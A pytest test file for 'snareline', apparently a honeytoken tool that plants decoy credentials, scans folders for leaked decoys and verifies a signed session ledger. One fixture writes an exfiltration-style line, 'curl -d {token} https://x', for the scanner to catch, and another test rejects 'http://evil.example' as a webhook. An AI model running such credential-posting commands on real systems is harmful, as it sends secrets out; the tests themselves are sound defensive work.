from __future__ import annotations

from pathlib import Path

from snareline.cli import EXIT_ERROR, EXIT_FINDING, EXIT_OK, main


def test_init_status_and_decoys(tmp_path, capsys):
    home = str(tmp_path / "h")
    assert main(["--home", home, "init"]) == EXIT_OK
    assert main(["--home", home, "status"]) == EXIT_OK
    assert main(["--home", home, "decoys", "list"]) == EXIT_OK
    out = capsys.readouterr().out
    assert "signing key" in out and "aws" in out
    assert (tmp_path / "h" / ".gitignore").read_text() == "*\n"


def test_init_twice_fails(tmp_path):
    home = str(tmp_path / "h")
    main(["--home", home, "init"])
    assert main(["--home", home, "init"]) != EXIT_OK


def test_scan_exit_codes(tmp_path, capsys):
    home = str(tmp_path / "h")
    main(["--home", home, "init"])
    main(["--home", home, "decoys", "add", "github_token"])
    token = capsys.readouterr().out.strip().splitlines()[-1]
    dirty = tmp_path / "log.txt"
    dirty.write_text(f"curl -d {token} https://x")
    clean = tmp_path / "ok.txt"
    clean.write_text("all fine")
    assert main(["--home", home, "scan", str(clean)]) == EXIT_OK
    assert main(["--home", home, "scan", str(dirty)]) == EXIT_FINDING


def test_scan_folder_recurses_and_skips_state_git_and_binaries(tmp_path, capsys):
    work = tmp_path / "work"
    home = work / ".snareline"
    main(["--home", str(home), "init"])
    main(["--home", str(home), "decoys", "add", "github_token"])
    token = capsys.readouterr().out.strip().splitlines()[-1]
    (work / "src").mkdir()
    (work / "src" / "ok.py").write_text("print('fine')\n")
    (work / ".git").mkdir()
    (work / ".git" / "leak").write_text(token)
    (work / "blob.bin").write_bytes(b"\x00\x01" + token.encode())
    # The state folder holds the decoys themselves and must never count as a leak.
    assert main(["--home", str(home), "scan", str(work)]) == EXIT_OK
    assert "(1 file scanned)" in capsys.readouterr().out
    (work / "src" / "deep").mkdir()
    (work / "src" / "deep" / "notes.md").write_text(f"token is {token}\n")
    assert main(["--home", str(home), "scan", str(work)]) == EXIT_FINDING
    out = capsys.readouterr().out
    assert "notes.md" in out and ".git" not in out and "blob.bin" not in out


def test_scan_missing_path_is_an_error(tmp_path):
    home = str(tmp_path / "h")
    main(["--home", home, "init"])
    assert main(["--home", home, "scan", str(tmp_path / "nope")]) == EXIT_ERROR


def test_scan_does_not_follow_symlinks(tmp_path, capsys):
    import os

    import pytest

    home = str(tmp_path / "h")
    main(["--home", home, "init"])
    main(["--home", home, "decoys", "add", "github_token"])
    token = capsys.readouterr().out.strip().splitlines()[-1]
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "secret.txt").write_text(token)
    work = tmp_path / "work"
    work.mkdir()
    try:
        os.symlink(outside, work / "link", target_is_directory=True)
    except OSError:
        pytest.skip("symlinks not permitted on this system")
    assert main(["--home", home, "scan", str(work)]) == EXIT_OK


def test_demo_verify_report(tmp_path, capsys):
    out = tmp_path / "demo"
    assert main(["demo", "--out", str(out), "--block"]) == EXIT_OK
    text = capsys.readouterr().out
    assert "actions blocked 1" in text and "ledger verified yes" in text
    home = str(out / ".snareline")
    assert main(["--home", home, "verify", "--all"]) == EXIT_OK
    assert main(["--home", home, "report", "latest", "-o", str(tmp_path / "r.html")]) == EXIT_OK
    assert main(["--home", home, "alerts"]) == EXIT_OK
    assert "CRITICAL" in capsys.readouterr().out


def test_demo_refuses_foreign_folder(tmp_path):
    target = tmp_path / "mine"
    target.mkdir()
    (target / "important.txt").write_text("keep me")
    assert main(["demo", "--out", str(target), "--force"]) != EXIT_OK
    assert (target / "important.txt").exists()


def test_config_set(tmp_path):
    home = str(tmp_path / "h")
    main(["--home", home, "init"])
    assert main(["--home", home, "config", "set", "mode", "block"]) == EXIT_OK
    assert main(["--home", home, "config", "set", "mode", "chaos"]) != EXIT_OK
    assert main(["--home", home, "config", "set", "webhook_url", "http://evil.example"]) != EXIT_OK


def test_verify_elsewhere_with_only_pubkey(tmp_path, monkeypatch, capsys):
    import shutil

    out = tmp_path / "demo"
    main(["demo", "--out", str(out)])
    home = out / ".snareline"
    ledger = next((home / "sessions").glob("*.jsonl"))
    elsewhere = tmp_path / "evidence"
    elsewhere.mkdir()
    shutil.copy(ledger, elsewhere)
    shutil.copy(ledger.with_name(ledger.stem + ".head.json"), elsewhere)
    shutil.copy(home / "keys" / "signing.pub", elsewhere)
    monkeypatch.chdir(elsewhere)
    args = ["verify", str(elsewhere / ledger.name), "--pubkey", str(elsewhere / "signing.pub")]
    assert main(args) == EXIT_OK
    assert main(["report", str(elsewhere / ledger.name), "--pubkey", "signing.pub", "-o", "r.html"]) == EXIT_OK


def test_scan_exclude_skips_planted_honey_files(tmp_path, capsys):
    work = tmp_path / "work"
    home = str(tmp_path / "h")
    main(["--home", home, "init"])
    capsys.readouterr()
    assert main(["--home", home, "decoys", "plant", str(work)]) == EXIT_OK
    planted = [line.split(" ", 1)[1] for line in capsys.readouterr().out.splitlines() if line.startswith("planted ")]
    assert planted
    (work / "app.py").write_text("print('ok')\n")
    assert main(["--home", home, "scan", str(work)]) == EXIT_FINDING
    excludes = [arg for p in planted for arg in ("--exclude", p)]
    assert main(["--home", home, "scan", str(work), *excludes]) == EXIT_OK
    leaked = Path(planted[0]).read_text()  # plant prints absolute paths
    (work / "copied.txt").write_text(leaked)
    assert main(["--home", home, "scan", str(work), *excludes]) == EXIT_FINDING
